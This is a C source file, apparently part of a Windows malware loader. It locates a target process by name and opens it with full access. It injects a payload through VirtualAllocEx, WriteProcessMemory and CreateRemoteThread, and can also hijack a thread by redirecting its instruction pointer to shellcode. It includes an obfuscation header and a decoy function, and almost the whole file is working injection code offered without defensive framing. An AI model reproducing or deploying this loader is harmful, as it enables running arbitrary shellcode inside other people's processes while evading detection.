#include "Inject.h"
#include "obfuscation.h"
#include <stdio.h>
#include <winternl.h>

typedef NTSTATUS(NTAPI* fnNtQuerySystemInformation)(
		        SYSTEM_INFORMATION_CLASS SystemInformationClass,
		        PVOID                    SystemInformation,
		        ULONG                    SystemInformationLength,
		        PULONG                   ReturnLength
);


BOOL EnumerateProcess(LPCSTR ProcName, DWORD* pPID, HANDLE* hPROCESS) {

	fnNtQuerySystemInformation           pNtQuerySystemInformation = NULL;
	ULONG					             uReturn1                  = NULL,
							             uReturn2				   = NULL;
	PSYSTEM_PROCESS_INFORMATION			 SysProcInfo               = NULL;
	NTSTATUS					         STATUS                    = NULL;
	PVOID							     ValueToFree               = NULL;
	wchar_t wProcName[MAX_PATH] = { 0 };
	MultiByteToWideChar(CP_ACP, 0, ProcName, -1, wProcName, MAX_PATH);


	pNtQuerySystemInformation = (fnNtQuerySystemInformation)GetProcAddress(GetModuleHandle(L"NTDLL.DLL"), "NtQuerySystemInformation");

	pNtQuerySystemInformation(SystemProcessInformation, NULL, NULL, &uReturn1);

	SysProcInfo = (PSYSTEM_PROCESS_INFORMATION)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, (SIZE_T)uReturn1);

	ValueToFree = SysProcInfo;

	STATUS = pNtQuerySystemInformation(SystemProcessInformation, SysProcInfo, uReturn1, &uReturn2);

	while (TRUE) {
		if (SysProcInfo->ImageName.Length && wcscmp(SysProcInfo->ImageName.Buffer, wProcName) == 0) {
			*pPID = SysProcInfo->UniqueProcessId;
			*hPROCESS = OpenProcess(PROCESS_ALL_ACCESS, FALSE, (DWORD)SysProcInfo->UniqueProcessId);

			break;
		}

		if (!SysProcInfo->NextEntryOffset)
			break;

		SysProcInfo = (PSYSTEM_PROCESS_INFORMATION)((ULONG_PTR)SysProcInfo + SysProcInfo->NextEntryOffset);
	}

	HeapFree(GetProcessHeap(), 0, ValueToFree);
	if (*pPID == NULL || *hPROCESS == NULL)
		return FALSE;
	
	return TRUE;
};



BOOL Inject(HANDLE* hProcess, unsigned char* pPayload, SIZE_T sPayload) {

	PVOID pAddress = NULL;
	DWORD oldProtect = 0;
	HANDLE hThread = NULL;
	

	pAddress = VirtualAllocEx(*hProcess, NULL, sPayload, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

	WriteProcessMemory(*hProcess, pAddress, pPayload, sPayload, NULL);

	VirtualProtectEx(*hProcess, pAddress, sPayload, PAGE_EXECUTE_READWRITE, &oldProtect);

	hThread = CreateRemoteThread(*hProcess, NULL, NULL, pAddress, NULL, NULL, NULL);

	WaitForSingleObject(hThread, INFINITE);
	CloseHandle(hThread);

	return TRUE;
};


BOOL ThreadHijacking(IN PBYTE Shellcode, IN SIZE_T sShellcode, HANDLE* hThread) {
	PVOID pAddress = NULL;
	DWORD oldProtect = 0;
	CONTEXT ThreadCtx = {
		.ContextFlags = CONTEXT_CONTROL
	};


	pAddress = VirtualAlloc(NULL, sShellcode, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

	memcpy(pAddress, Shellcode, sShellcode);
	memset(Shellcode, 0, sShellcode);

	VirtualProtect(pAddress, sShellcode, PAGE_EXECUTE_READWRITE, &oldProtect);

	GetThreadContext(*hThread, &ThreadCtx);

	ThreadCtx.Rip = pAddress;

	SetThreadContext(*hThread, &ThreadCtx);

	return TRUE;

}


VOID FunctionSacrificie() {
	int j = rand();
	int a = j * j;
};

